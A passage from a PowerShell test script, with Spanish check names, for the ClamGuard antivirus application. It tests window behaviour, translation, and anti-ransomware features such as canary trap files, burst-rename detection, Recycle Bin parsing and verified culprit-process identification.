    Check 'Ventana: con el residente activo cerrar durante una busqueda de IOC oculta y no la cancela' ((-not $iBlocks3) -and $ev.Cancel -and -not $iHidVisible -and $script:exitMsgs.Count -eq 0 -and -not $ctsI3.IsCancellationRequested) "visible=$iHidVisible mensajes=$($script:exitMsgs.Count) cancelada=$($ctsI3.IsCancellationRequested)"
    $ipmSearching.SetValue($ipm, $false)
    $ipmCts.SetValue($ipm, $null)
    $setRunningMf.Invoke($ipm, @($false, $null))
    $mf.Ask = $null
    $mf.ResidentRunningCheck = $null

    # Un MessageBox o un dialogo de archivo de una pagina deshabilita la ventana: no se reinicia.
    $null = $mf.Handle
    [void][CgTestUser32]::EnableWindow($mf.Handle, $false)
    $restartDisabled = $mf.CanRestartNow()
    [void][CgTestUser32]::EnableWindow($mf.Handle, $true)
    Check 'Ventana: con la ventana deshabilitada por un modal no se reinicia' ((-not $restartDisabled) -and $mf.CanRestartNow()) "deshabilitada=$restartDisabled"

    $mf.ClientSize = New-Object System.Drawing.Size 1320, 800
    $null = $mf.NavigateTo('panel', $true)
    $mf.PerformLayout()
    $dash = $mf.Pages.Get('panel')
    $titles = @(Get-Descendants $dash | Where-Object { $_.Name -eq 'CardTitle' })
    $descs = @(Get-Descendants $dash | Where-Object { $_.Name -eq 'CardDescription' })
    $wrap = [System.Windows.Forms.TextFormatFlags]'WordBreak, TextBoxControl'
    $cut = New-Object System.Collections.ArrayList
    foreach ($l in $titles) { if ([System.Windows.Forms.TextRenderer]::MeasureText($l.Text, $l.Font).Width -gt $l.Width) { [void]$cut.Add($l.Text) } }
    foreach ($l in $descs) { if ([System.Windows.Forms.TextRenderer]::MeasureText($l.Text, $l.Font, (New-Object System.Drawing.Size $l.Width, 10000), $wrap).Height -gt $l.Height) { [void]$cut.Add($l.Text) } }
    Check 'Ventana: en el tamano por defecto los textos de las tarjetas caben' ($titles.Count -eq 6 -and $descs.Count -eq 6 -and $cut.Count -eq 0) "titulos=$($titles.Count) cortados: $($cut -join ' / ')"
    $mf.Size = $mf.MinimumSize
    $mf.PerformLayout()
    $noEllipsis = @(@($titles) + @($descs) | Where-Object { -not $_.AutoEllipsis })
    Check 'Ventana: en el tamano minimo los textos de las tarjetas acaban en puntos suspensivos' ($titles.Count -eq 6 -and $noEllipsis.Count -eq 0)

    $null = $mf.NavigateTo('settings', $true)
    $sp.RemovableToggle.Toggle()
    $mf.AskUnsaved = $askCancel
    $script:unsavedAsks = 0
    $mf.Show()
    $mfType.GetMethod('HideToTray', $npi).Invoke($mf, @())
    Check 'Ventana: ocultar a la bandeja con cambios pregunta' ($mf.Visible -and $script:unsavedAsks -eq 1) "visible=$($mf.Visible) preguntas=$($script:unsavedAsks)"
    Check 'Ventana: HideToTray sigue siendo privado' ($mfType.GetMethod('HideToTray') -eq $null)
    $sp.Discard()
    # Ajustes con cambios aunque la pagina actual sea Panel: se muestra Ajustes y se pregunta.
    $sp.RemovableToggle.Toggle()
    $null = $mf.NavigateTo('panel', $false)
    $script:unsavedAsks = 0
    $mfType.GetMethod('HideToTray', $npi).Invoke($mf, @())
    Check 'Ventana: ocultar con cambios en Ajustes desde otra pagina pregunta en Ajustes' ($mf.Visible -and $script:unsavedAsks -eq 1 -and $mf.Pages.CurrentKey -eq 'settings') "visible=$($mf.Visible) preguntas=$($script:unsavedAsks) pagina=$($mf.Pages.CurrentKey)"
    $sp.Discard()
} catch {
    Check 'Ventana: las pruebas se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($mf -ne $null) { $mf.Dispose() }
}

# Ventana en ingles: menu y Ajustes traducidos al anadirse.
$enForm = $null
try {
    $cgSettings.Language = 'en'
    $cgSettings.Save()
    [ClamGuard.L10n]::Load('en')
    $enForm = [ClamGuard.MainForm]::new($false, $null, $true)
    # En la aplicacion lo hace L10n.HookApplication al abrirse la ventana.
    [ClamGuard.L10n]::Apply($enForm)
    $null = $enForm.NavigateTo('settings', $false)
    $enPage = $enForm.Pages.Current
    foreach ($c in (Get-Descendants $enPage)) { $null = $c.Handle }
    $untranslated = New-Object System.Collections.ArrayList
    $swept = @($enForm.Nav.Controls) + @(Get-Descendants $enPage)
    foreach ($c in $swept) {
        if ($c -is [System.Windows.Forms.TextBoxBase] -or $c -is [System.Windows.Forms.ListBox] -or $c -is [System.Windows.Forms.NumericUpDown]) { continue }
        if ($c -is [System.Windows.Forms.ComboBox] -and $c.Items.Contains('English')) { continue }
        $text = [string]$c.Text
        if ($text.IndexOfAny($accents) -ge 0) { [void]$untranslated.Add($text) }
    }
    $enTexts = @($enForm.Nav.Controls | Where-Object { $_ -is [ClamGuard.NavItem] } | ForEach-Object { $_.Text })
    $expected = @('Dashboard', 'Firewall', 'Quarantine', 'IOC', 'Audit', 'History', 'Settings', 'About')
    $missing = @($expected | Where-Object { $enTexts -notcontains $_ })
    Check 'Ventana: menu y Ajustes traducidos al ingles' ($untranslated.Count -eq 0 -and $missing.Count -eq 0 -and $enPage -is [ClamGuard.SettingsPage]) ("sin traducir: " + (($untranslated | Select-Object -First 3) -join ' / ') + " faltan: " + ($missing -join ','))
} catch {
    Check 'Ventana: la prueba en ingles se ejecuta sin errores' $false $_.Exception.Message
} finally {
    if ($enForm -ne $null) { $enForm.Dispose() }
    [ClamGuard.L10n]::Load('es-ES')
    $cgSettings.Language = 'es-ES'
    $cgSettings.Save()
}

Section 'Anti-ransomware: ajustes'
$s = New-Object ClamGuard.AppSettings
Check 'Anti-ransomware activado por defecto' ($s.AntiRansomwareEnabled -eq $true)
$json = '{"ClamdPort":3310,"OnAccessEnabled":true}'
$path = Join-Path $env:CLAMGUARD_DATA 'settings.json'
[IO.File]::WriteAllText($path, $json)
$loaded = [ClamGuard.AppSettings]::Load()
Check 'Una configuracion antigua sin el campo queda activada' ($loaded.AntiRansomwareEnabled -eq $true)
Remove-Item $path

Section 'Anti-ransomware: trampas'
$tag = [ClamGuard.CanaryStore]::MachineTag()
Check 'Etiqueta de equipo saneada' ($tag -match '^[A-Za-z0-9-]+$')
Check 'La etiqueta lleva un sufijo unico del equipo (MachineGuid)' ($tag -match '-[0-9a-f]{4}$') $tag
$names = [ClamGuard.CanaryStore]::CanaryNames('PC-1')
Check 'Nombres de trampa' ($names[0] -eq '!!!ClamGuard-no-tocar-PC-1.docx' -and $names[1] -eq '~~~ClamGuard-no-tocar-PC-1.xlsx')
Check 'Patron de trampa de cualquier equipo' ([ClamGuard.CanaryStore]::IsCanaryName('~~~ClamGuard-no-tocar-OTRO.xlsx'))
Check 'Un archivo normal no es trampa' (-not [ClamGuard.CanaryStore]::IsCanaryName('informe.docx'))
Check 'Un exe con nombre de trampa no es trampa' (-not [ClamGuard.CanaryStore]::IsCanaryName('!!!ClamGuard-no-tocar-x.exe'))
Check 'Extension cruzada no es trampa' (-not [ClamGuard.CanaryStore]::IsCanaryName('!!!ClamGuard-no-tocar-PC-1.xlsx'))
Check 'Etiqueta vacia no es trampa' (-not [ClamGuard.CanaryStore]::IsCanaryName('!!!ClamGuard-no-tocar-.docx'))
Check 'Mayusculas y minusculas indiferentes' ([ClamGuard.CanaryStore]::IsCanaryName('!!!clamguard-NO-TOCAR-pc-1.DOCX'))
$roots = New-Object 'System.Collections.Generic.List[string]'
$r1 = Join-Path $work 'canary\Docs'; $r2 = Join-Path $work 'canary\AppData\Local\Temp'
New-Item -ItemType Directory $r1, $r2 -Force | Out-Null
$roots.Add($r1); $roots.Add($r2); $roots.Add((Join-Path $work 'canary\NoExiste'))
$cr = [ClamGuard.CanaryStore]::CanaryRoots($roots)
Check 'Temp no lleva trampas' (-not ($cr -contains $r2) -and ($cr -contains $r1))
$store = New-Object ClamGuard.CanaryStore((Join-Path $work 'canaries.txt'), 'PC-1')
$made = $store.Ensure($cr)
Check 'Se crean 2 trampas y la raiz inexistente no rompe' ($made.Count -eq 2)
$c0 = Join-Path $r1 $names[0]
Check 'Trampa oculta y no de sistema' (((Get-Item $c0 -Force).Attributes -band [IO.FileAttributes]::Hidden) -and -not ((Get-Item $c0 -Force).Attributes -band [IO.FileAttributes]::System))
Check 'Trampa intacta' ($store.Check($c0) -eq [ClamGuard.CanaryState]::Intact)
$fs = New-Object IO.FileStream($c0, [IO.FileMode]::Open, [IO.FileAccess]::Write); $fs.Write([byte[]](1..200), 0, 200); $fs.SetLength(200); $fs.Close()
Check 'Trampa modificada' ($store.Check($c0) -eq [ClamGuard.CanaryState]::Modified)
Remove-Item $c0 -Force
Check 'Trampa ausente' ($store.Check($c0) -eq [ClamGuard.CanaryState]::Missing)
$store.Recreate($c0)
Check 'Trampa recreada intacta' ($store.Check($c0) -eq [ClamGuard.CanaryState]::Intact)
function Set-Bytes([string]$p, [byte[]]$b) { $f = [IO.File]::Open($p, 'Open', 'ReadWrite', 'ReadWrite'); try { $f.SetLength(0); $f.Write($b, 0, $b.Length) } finally { $f.Dispose() } }
$oldCopy = [IO.File]::ReadAllBytes($c0)
$store.Recreate($c0)
Check 'Recrear da exactamente los mismos bytes' ([Convert]::ToBase64String($oldCopy) -eq [Convert]::ToBase64String([IO.File]::ReadAllBytes($c0)))
Check 'Contenido de 4 a 7 KB con cabecera ZIP' ($oldCopy.Length -ge 4096 -and $oldCopy.Length -le 7168 -and $oldCopy[0] -eq 0x50 -and $oldCopy[1] -eq 0x4B)
Set-Bytes $c0 ([byte[]](1..100))
Check 'Trampa sobrescrita: modificada' ($store.Check($c0) -eq [ClamGuard.CanaryState]::Modified)
Set-Bytes $c0 $oldCopy
Check 'Restaurar una copia antigua de la trampa: intacta' ($store.Check($c0) -eq [ClamGuard.CanaryState]::Intact)
$store2 = New-Object ClamGuard.CanaryStore((Join-Path $work 'canaries-copia.txt'), 'PC-1')
[void]$store2.Ensure($cr)
Check 'Otro manifiesto con la misma etiqueta adopta la trampa existente' ($store2.Check($c0) -eq [ClamGuard.CanaryState]::Intact)
$lockFs = [IO.File]::Open($c0, 'Open', 'ReadWrite', 'None')
try { $lockedState = $store.Check($c0) } finally { $lockFs.Dispose() }
Check 'Trampa bloqueada en exclusiva: ilegible, no modificada' ($lockedState -eq [ClamGuard.CanaryState]::Unreadable) ([string]$lockedState)
Check 'Al liberarla vuelve a estar intacta' ($store.Check($c0) -eq [ClamGuard.CanaryState]::Intact)
$foreign = Join-Path $r1 '!!!ClamGuard-no-tocar-OTRO.docx'; Set-Content $foreign 'x'
Check 'Trampa de otro equipo detectada como ajena' ($store.IsForeignCanary($foreign) -and -not $store.IsOwnCanary($foreign))
$store.RemoveAll()
Check 'RemoveAll borra las trampas propias' (-not (Test-Path $c0) -and (Test-Path $foreign))
$mig = Join-Path $work 'canary\Mig'; New-Item -ItemType Directory $mig -Force | Out-Null
$ml = New-Object 'System.Collections.Generic.List[string]'; $ml.Add($mig)
$mm = Join-Path $work 'mig-canaries.txt'
$oldStore = New-Object ClamGuard.CanaryStore($mm, 'PC-1'); [void]$oldStore.Ensure($ml)
$oldTrap = Join-Path $mig '!!!ClamGuard-no-tocar-PC-1.docx'
$alien = Join-Path $mig '!!!ClamGuard-no-tocar-OTRO-12ab.docx'; Set-Content $alien 'x'
$newStore = New-Object ClamGuard.CanaryStore($mm, 'PC-1-ab12'); [void]$newStore.Ensure($ml)
Check 'Las trampas propias con la etiqueta antigua se retiran' ((-not (Test-Path $oldTrap)) -and -not ($newStore.All() -contains $oldTrap))
Check 'Se crean las de la etiqueta nueva' (Test-Path (Join-Path $mig '!!!ClamGuard-no-tocar-PC-1-ab12.docx'))
Check 'Las trampas de otros equipos no se tocan' (Test-Path $alien)
$newStore.RemoveAll()
# Espera por carpeta cuando no se pueden crear las trampas (1 h, 6 h, 24 h)
$bo = Join-Path $work 'canary\Bloq'; New-Item -ItemType Directory $bo -Force | Out-Null
$boTrap = Join-Path $bo '!!!ClamGuard-no-tocar-PC-1.docx'
New-Item -ItemType Directory $boTrap -Force | Out-Null
$bl = New-Object 'System.Collections.Generic.List[string]'; $bl.Add($bo)
$bs = New-Object ClamGuard.CanaryStore((Join-Path $work 'bo-canaries.txt'), 'PC-1')
$global:cgBoNow = [DateTime]::UtcNow
$bs.UtcNow = [Func[DateTime]]{ $global:cgBoNow }
[void]$bs.Ensure($bl)
Check 'No se puede crear la trampa: espera de 1 h' ([Math]::Abs(($bs.CreateBackoffUntil($bo) - $global:cgBoNow).TotalHours - 1) -lt 0.01)
$global:cgBoNow = $global:cgBoNow.AddMinutes(61)
[void]$bs.Ensure($bl)
Check 'Segundo fallo: espera de 6 h' ([Math]::Abs(($bs.CreateBackoffUntil($bo) - $global:cgBoNow).TotalHours - 6) -lt 0.01)
Remove-Item $boTrap -Force
[void]$bs.Ensure($bl)
Check 'Durante la espera no se reintenta' (-not (Test-Path $boTrap))
$global:cgBoNow = $global:cgBoNow.AddHours(7)
[void]$bs.Ensure($bl)
Check 'Pasada la espera se crea y se olvida la espera' ((Test-Path $boTrap) -and $bs.CreateBackoffUntil($bo) -eq [DateTime]::MinValue)
$bs.RemoveAll()

Section 'Anti-ransomware: reglas'
$R = [ClamGuard.RansomwareRules]; $C = [ClamGuard.TrapChange]; $D = [ClamGuard.TrapDecision]
Check 'Sin cambio real (OneDrive) no hay alarma' ($R::Decide($C::Unchanged, 50) -eq $D::Ignore)
Check 'Trampa modificada: alarma' ($R::Decide($C::Modified, 0) -eq $D::Alarm)
Check 'Trampa renombrada: alarma' ($R::Decide($C::Renamed, 0) -eq $D::Alarm)
Check 'Trampa borrada sin actividad: recrear en silencio' ($R::Decide($C::Deleted, 4) -eq $D::RecreateQuietly)
Check 'Trampa borrada con actividad: alarma' ($R::Decide($C::Deleted, 5) -eq $D::Alarm)
Check 'Ruido: archivo temporal de Office' ($R::IsNoise('C:\d\~$informe.docx'))
Check 'Ruido: carpeta .git' ($R::IsNoise('C:\repo\.git\index'))
Check 'Cambio de extension' ($R::IsExtensionChange('C:\d\a.jpg', 'C:\d\a.jpg.locked'))
Check 'Mismo nombre de extension no cuenta' (-not $R::IsExtensionChange('C:\d\a.JPG', 'C:\d\b.jpg'))
$t0 = [DateTime]::UtcNow
$aw = New-Object ClamGuard.ActivityWindow([TimeSpan]::FromSeconds(10))
$aw.Add('C:\d', 'C:\d\viejo.txt', $t0.AddSeconds(-30))
1..5 | ForEach-Object { $aw.Add('C:\d', "C:\d\f$_.txt", $t0.AddSeconds($_)) }
Check 'Ventana de actividad cuenta solo +-10 s' ($aw.Count('C:\d', $t0) -eq 5)
Check 'Ventana de actividad separa raices' ($aw.Count('C:\otra', $t0) -eq 0)
$awd = New-Object ClamGuard.ActivityWindow([TimeSpan]::FromSeconds(10))
1..10 | ForEach-Object { $awd.Add('C:\d', 'C:\d\mismo.docx', $t0.AddMilliseconds($_ * 100)) }
Check 'Actividad: el mismo archivo cambiado 10 veces cuenta 1' ($awd.Count('C:\d', $t0) -eq 1)
1..4 | ForEach-Object { $awd.Add('C:\d', "C:\d\otro$_.docx", $t0.AddSeconds(8)) }
Check 'Actividad: cuenta archivos distintos' ($awd.Count('C:\d', $t0) -eq 5)
Check 'Actividad posterior al borrado cuenta en la ventana' ($awd.Count('C:\d', $t0.AddSeconds(-1)) -eq 5)
$awp = New-Object ClamGuard.ActivityWindow([TimeSpan]::FromSeconds(10))
1..100 | ForEach-Object { $awp.Add('C:\d', "C:\d\a$_.txt", $t0) }
$awp.Add('C:\d', 'C:\d\tarde.txt', $t0.AddSeconds(31))
Check 'Actividad: Add poda lo que ya no puede contar' ($awp.Stored('C:\d') -eq 1)
$awc = New-Object ClamGuard.ActivityWindow([TimeSpan]::FromSeconds(10))
for ($i = 0; $i -lt 20010; $i++) { $awc.Add('C:\d', 'C:\d\x.txt', $t0) }
Check 'Actividad: tope por raiz' ($awc.Stored('C:\d') -eq 20000)
Check 'Borrado con poca actividad aun: se aplaza' ($R::DecideDeleted(4, $false, $false) -eq $D::Defer)
Check 'Borrado con actividad: alarma sin esperar' ($R::DecideDeleted(5, $false, $false) -eq $D::Alarm)
Check 'Borrado: al cerrar la ventana sin actividad, recrear' ($R::DecideDeleted(4, $true, $false) -eq $D::RecreateQuietly)
Check 'Borrado: actividad tardia dentro de la ventana, alarma' ($R::DecideDeleted(6, $true, $false) -eq $D::Alarm)
Check 'Borrado enviado a la Papelera: recrear aunque haya actividad' ($R::DecideDeleted(9, $true, $true) -eq $D::RecreateQuietly)
$th = New-Object ClamGuard.KeyedThrottle([TimeSpan]::FromMinutes(10))
$thOk = $th.Allow('C:\d', $t0) -and -not $th.Allow('C:\d', $t0.AddMinutes(1)) -and $th.Allow('C:\e', $t0.AddMinutes(1)) -and $th.Allow('C:\d', $t0.AddMinutes(11))
Check 'Limitador por raiz (avisos de desbordamiento)' $thOk
function New-RecycleInfo([string]$p, [int]$ver) {
    $ms = New-Object IO.MemoryStream; $bw = New-Object IO.BinaryWriter($ms)
    $bw.Write([long]$ver); $bw.Write([long]1234); $bw.Write([DateTime]::UtcNow.ToFileTimeUtc())
    $chars = [Text.Encoding]::Unicode.GetBytes($p + [char]0)
    if ($ver -eq 2) { $bw.Write([int]($p.Length + 1)); $bw.Write($chars) }
    else { $buf = New-Object byte[] 520; [Array]::Copy($chars, $buf, [Math]::Min(520, $chars.Length)); $bw.Write($buf) }
    $bw.Flush(); return ,$ms.ToArray()
}
Check 'Papelera: ruta original de un $I (Windows 10)' ($R::RecycleInfoPath((New-RecycleInfo 'C:\d\a.docx' 2)) -eq 'C:\d\a.docx')
Check 'Papelera: ruta original de un $I (Windows 7)' ($R::RecycleInfoPath((New-RecycleInfo 'C:\d\b.docx' 1)) -eq 'C:\d\b.docx')
Check 'Papelera: datos no validos' ($null -eq $R::RecycleInfoPath([byte[]](1, 2, 3)))
Check 'Papelera: ruta dentro de $Recycle.Bin' ($R::IsInRecycleBin('D:\$Recycle.Bin\S-1-5-21-1\$R1.docx') -and -not $R::IsInRecycleBin('D:\docs\a.docx'))
$rbRoot = Join-Path $work 'rbtest\$Recycle.Bin'; $rbSid = Join-Path $rbRoot 'S-1-5-21-1-2-3-1001'
New-Item -ItemType Directory $rbSid -Force | Out-Null
$rbTrap = Join-Path $work 'rbtest\Docs\!!!ClamGuard-no-tocar-PC-1.docx'
[IO.File]::WriteAllBytes((Join-Path $rbSid '$IAB12CD.docx'), (New-RecycleInfo $rbTrap 2))
$G = [ClamGuard.RansomwareGuard]; $nowU = [DateTime]::UtcNow
Check 'Papelera: se encuentra el $I de la trampa en la ventana' ($G::FindRecycledDelete($rbRoot, $rbTrap, $nowU.AddSeconds(-10), $nowU.AddSeconds(10)))
Check 'Papelera: otra ruta no cuenta' (-not $G::FindRecycledDelete($rbRoot, (Join-Path $work 'rbtest\Docs\otra.docx'), $nowU.AddSeconds(-10), $nowU.AddSeconds(10)))
Check 'Papelera: fuera de la ventana no cuenta' (-not $G::FindRecycledDelete($rbRoot, $rbTrap, $nowU.AddHours(1), $nowU.AddHours(2)))
Check 'Papelera: carpeta inexistente no lanza' (-not $G::FindRecycledDelete((Join-Path $work 'nada'), $rbTrap, $nowU.AddSeconds(-10), $nowU.AddSeconds(10)))
$bd = New-Object ClamGuard.BurstDetector(20, [TimeSpan]::FromSeconds(10), [TimeSpan]::FromMinutes(10))
$hits = 0; for ($i = 0; $i -lt 40; $i++) { if ($bd.AddRename('C:\d', $t0.AddMilliseconds($i * 100))) { $hits++ } }
Check 'Rafaga: un solo aviso dentro del cooldown' ($hits -eq 1)
$slow = New-Object ClamGuard.BurstDetector(20, [TimeSpan]::FromSeconds(10), [TimeSpan]::FromMinutes(10))
$h2 = 0; for ($i = 0; $i -lt 40; $i++) { if ($slow.AddRename('C:\d', $t0.AddSeconds($i))) { $h2++ } }
Check 'Renombrados lentos no son rafaga' ($h2 -eq 0)
$bd2 = New-Object ClamGuard.BurstDetector(20, [TimeSpan]::FromSeconds(10), [TimeSpan]::FromMinutes(10))
for ($i = 0; $i -lt 20; $i++) { [void]$bd2.AddRename('C:\d', $t0.AddMilliseconds($i)) }
$again = $false; for ($i = 0; $i -lt 20; $i++) { if ($bd2.AddRename('C:\d', $t0.AddMinutes(11).AddMilliseconds($i))) { $again = $true } }
Check 'Rafaga: vuelve a avisar tras el cooldown' $again


Section 'Anti-ransomware: culpable'
$CF = [ClamGuard.CulpritFinder]
$held = Join-Path $work 'held.docx'; Set-Content $held 'x'
$fs = [IO.File]::Open($held, 'Open', 'ReadWrite', 'None')
$pids = $CF::ProcessesUsing($held)
$rmd = @($CF::ProcessesUsingDetailed($held) | Where-Object { $_.Pid -eq $PID })
$fs.Dispose()
$me = $CF::Identify($PID)
$myStart = (Get-Process -Id $PID).StartTime.ToUniversalTime().ToFileTimeUtc()
Check 'Identify: ejecutable y hora de inicio del propio proceso' ($me -ne $null -and $me.Image -like '*powershell.exe' -and $me.StartTime -eq $myStart)
Check 'Restart Manager da la misma hora de inicio que GetProcessTimes' ($rmd.Count -eq 1 -and $rmd[0].StartTime -eq $me.StartTime)
Check 'Restart Manager encuentra al proceso que tiene el archivo abierto' ($pids -contains $PID)
Check 'Restart Manager con archivo libre no devuelve nada' ($CF::ProcessesUsing($held).Length -eq 0)
Check 'Restart Manager con ruta inexistente no lanza' ($CF::ProcessesUsing((Join-Path $work 'nada.docx')).Length -eq 0)
Check 'ImagePath del propio proceso' ($CF::ImagePath($PID) -like '*powershell.exe')
$s = $CF::SampleWrites()
Check 'Muestreo de E/S incluye el propio proceso' ($s.ContainsKey($PID))
$b = New-Object 'System.Collections.Generic.Dictionary[int,uint64]'; $a = New-Object 'System.Collections.Generic.Dictionary[int,uint64]'
$b[10] = 0; $a[10] = 10MB; $b[20] = 0; $a[20] = 1MB; $b[30] = 0; $a[30] = 0
$all = [Func[int,bool]]{ param($p) $true }
Check 'Mayor escritor claro' ($CF::PickTopWriter($b, $a, 1.0, $all) -eq 10)
$a[20] = 4MB
Check 'Sin diferencia de 3x no hay culpable' ($CF::PickTopWriter($b, $a, 1.0, $all) -eq 0)
$a[20] = 1MB; $a[10] = 1MB
Check 'Por debajo de 2 MB/s no hay culpable' ($CF::PickTopWriter($b, $a, 1.0, $all) -eq 0)
$a[10] = 10MB
$not10 = [Func[int,bool]]{ param($p) $p -ne 10 }
Check 'Un mayor escritor no elegible no se sustituye por el segundo' ($CF::PickTopWriter($b, $a, 1.0, $not10) -eq 0)
Check 'System32 es de confianza' ($CF::IsTrustedImage((Join-Path $env:WINDIR 'System32\notepad.exe'), $null))
Check 'Program Files es de confianza' ($CF::IsTrustedImage((Join-Path $env:ProgramFiles 'X\y.exe'), $null))
$unsigned = Join-Path $work 'malo.exe'; [IO.File]::WriteAllBytes($unsigned, [byte[]](77,90,0,0))
Check 'Un exe sin firma en carpeta de usuario no es de confianza' (-not $CF::IsTrustedImage($unsigned, $null))
$mpcmd = Join-Path $env:ProgramFiles 'Windows Defender\MpCmdRun.exe'
if (Test-Path $mpcmd) {
    $signedCopy = Join-Path $work 'firmado.exe'; Copy-Item $mpcmd $signedCopy
    Check 'Un exe con firma valida fuera de Windows es de confianza' ($CF::IsTrustedImage($signedCopy, $null))
}
Check 'Defender ejecutandose desde ProgramData\...\Platform es de confianza' ($CF::IsTrustedImage((Join-Path $env:ProgramData 'Microsoft\Windows Defender\Platform\4.18.99999.9-0\MsMpEng.exe'), $null))
Check 'Un MsMpEng.exe en carpeta de usuario no es de Defender' (-not [ClamGuard.DefenderPaths]::IsDefenderImage((Join-Path $work 'MsMpEng.exe')))
Check 'Ruta vacia cuenta como de confianza' ($CF::IsTrustedImage($null, $null))
$sdt = [System.Collections.Generic.Dictionary`2].MakeGenericType([int], [ClamGuard.IoSample])
$tb = [Activator]::CreateInstance($sdt); $ta = [Activator]::CreateInstance($sdt)
$tb[10] = [ClamGuard.IoSample]::Create(0, 111); $ta[10] = [ClamGuard.IoSample]::Create(10MB, 111)
$tb[20] = [ClamGuard.IoSample]::Create(0, 222); $ta[20] = [ClamGuard.IoSample]::Create(1MB, 222)
Check 'Muestreo por (PID, inicio): mayor escritor claro' ($CF::PickTopWriterTimed($tb, $ta, 1.0, $all) -eq 10)
$ta[10] = [ClamGuard.IoSample]::Create(10MB, 999)
Check 'PID reutilizado entre las dos muestras: no es culpable' ($CF::PickTopWriterTimed($tb, $ta, 1.0, $all) -eq 0)
# Procesos propios (clamd copia lo que analiza) fuera de la clasificacion.
$eb = [Activator]::CreateInstance($sdt); $ea = [Activator]::CreateInstance($sdt)
$eb[50] = [ClamGuard.IoSample]::Create(0, 5); $ea[50] = [ClamGuard.IoSample]::Create(20MB, 5)
$eb[60] = [ClamGuard.IoSample]::Create(0, 6); $ea[60] = [ClamGuard.IoSample]::Create(4MB, 6)
$ex50 = [Func[int,bool]]{ param($p) $p -eq 50 }
$not50 = [Func[int,bool]]{ param($p) $p -ne 50 }
Check 'Escritor propio excluido (20 MB/s): gana el candidato (4 MB/s)' ($CF::PickTopWriterTimed($eb, $ea, 1.0, $not50, $ex50) -eq 60)
Check 'Sin la exclusion, el escritor propio impide deducir: 0' ($CF::PickTopWriterTimed($eb, $ea, 1.0, $not50) -eq 0)
$ob = [Activator]::CreateInstance($sdt); $oa = [Activator]::CreateInstance($sdt)
$ob[50] = [ClamGuard.IoSample]::Create(0, 5); $oa[50] = [ClamGuard.IoSample]::Create(20MB, 5)
Check 'Solo escribe un proceso excluido: 0' ($CF::PickTopWriterTimed($ob, $oa, 1.0, $all, $ex50) -eq 0)
# Corte verificado sobre el propio proceso: todas las comprobaciones lo rechazan, nunca se corta.
$kd = $null
Check 'Corte: ejecutable distinto, no se corta' ($CF::TerminateVerified($PID, 'C:\otro\malo.exe', $me.StartTime, $null, [ref]$kd) -eq [ClamGuard.KillOutcome]::NotVerified) $kd
Check 'Corte: hora de inicio distinta (PID reutilizado), no se corta' ($CF::TerminateVerified($PID, $me.Image, $me.StartTime + 1, $null, [ref]$kd) -eq [ClamGuard.KillOutcome]::NotVerified) $kd
Check 'Corte: ejecutable de confianza, no se corta aunque coincida todo' (($CF::TerminateVerified($PID, $me.Image, $me.StartTime, $null, [ref]$kd) -eq [ClamGuard.KillOutcome]::NotVerified) -and $kd -like '*confianza*') $kd
Check 'Corte: sin hora de inicio no se corta' ($CF::TerminateVerified($PID, $me.Image, 0, $null, [ref]$kd) -eq [ClamGuard.KillOutcome]::NotVerified)
Check 'Explorer es de confianza silenciosa' ($CF::IsQuietTrusted((Join-Path $env:WINDIR 'explorer.exe')))
$prof = [ClamGuard.AppPaths]::UserProfileDirectories()[0]
Check 'OneDrive por usuario es de confianza silenciosa' ($CF::IsQuietTrusted((Join-Path $prof 'AppData\Local\Microsoft\OneDrive\OneDrive.exe')))
Check 'OneDrive.exe en otra carpeta no es de confianza silenciosa' (-not $CF::IsQuietTrusted((Join-Path $work 'OneDrive.exe')))
$wtemp = Join-Path $env:WINDIR 'Temp\malo.exe'
Check 'Un exe sin firma en C:\Windows\Temp no es de confianza' (-not $CF::IsTrustedImage($wtemp, $null))
Check 'Un exe en spool\drivers\color no es de confianza' (-not $CF::IsTrustedImage((Join-Path $env:WINDIR 'System32\spool\drivers\color\x.exe'), $null))
Check 'System32 sigue siendo de confianza' ($CF::IsTrustedImage((Join-Path $env:WINDIR 'System32\notepad.exe'), $null))

Section 'Anti-ransomware: orquestador'
$gRoot = Join-Path $work 'guard\Docs'; New-Item -ItemType Directory $gRoot -Force | Out-Null
$cts = New-Object System.Threading.CancellationTokenSource
$cfg = New-Object ClamGuard.AppSettings
$guard = $null; $gk = $null; $gf = $null
function Wait-Until([scriptblock]$cond, [int]$ms = 8000) { $sw = [Diagnostics.Stopwatch]::StartNew(); while ($sw.ElapsedMilliseconds -lt $ms) { if (& $cond) { return $true }; Start-Sleep -Milliseconds 200 }; return $false }
function TrapAlarms([string]$trap) { return @($guard.RecordedAlarms() | Where-Object { $_.CanaryPath -eq $trap }) }
try {
    $guard = [ClamGuard.RansomwareGuard]::ForTesting($cfg, $cts.Token, (Join-Path $work 'guard-canaries.txt'))
    $gl = New-Object 'System.Collections.Generic.List[string]'; $gl.Add($gRoot)
    # Raices extra para las pruebas de verificacion (una por caso: las alarmas se agrupan por raiz).
    $vRoots = @('V1', 'V2', 'V3', 'V4') | ForEach-Object { $p = Join-Path $work ('guard' + $_); New-Item -ItemType Directory $p -Force | Out-Null; $gl.Add($p); $p }
    # Raices de los borrados diferidos, con archivos ya creados (sin eventos) para generar actividad despues.
    $gD = Join-Path $work 'guardD'; $gR = Join-Path $work 'guardR'
    foreach ($d in @($gD, $gR)) { New-Item -ItemType Directory $d -Force | Out-Null; $gl.Add($d); 1..6 | ForEach-Object { Set-Content (Join-Path $d "act$_.txt") 'a' } }
    1..6 | ForEach-Object { Set-Content (Join-Path $gRoot "borrar$_.txt") 'b' }
    $rbGuard = Join-Path $work 'rbguard\$Recycle.Bin'; $rbGuardSid = Join-Path $rbGuard 'S-1-5-21-9-9-9-1001'
    New-Item -ItemType Directory $rbGuardSid -Force | Out-Null
    $guard.RecycleBinRoot = $rbGuard
    $guard.Start(); $guard.UpdateRoots($gl)
    $tag = [ClamGuard.CanaryStore]::MachineTag(); $trapName = [ClamGuard.CanaryStore]::CanaryNames($tag)[0]
    $gc = Join-Path $gRoot $trapName; $dTrap = Join-Path $gD $trapName; $rTrap = Join-Path $gR $trapName
    Check 'El orquestador crea las trampas' ((Test-Path $gc) -and (Test-Path $dTrap) -and (Test-Path $rTrap))

    # Borrado con otros archivos BORRADOS alrededor (no cuentan) y borrado enviado a la Papelera
    # con actividad: los dos se recrean sin alarma, y solo despues de decidir.
    1..6 | ForEach-Object { Remove-Item (Join-Path $gRoot "borrar$_.txt") -Force }
    Remove-Item $gc -Force
    Remove-Item $rTrap -Force
    [IO.File]::WriteAllBytes((Join-Path $rbGuardSid '$IRB0001.docx'), (New-RecycleInfo $rTrap 2))
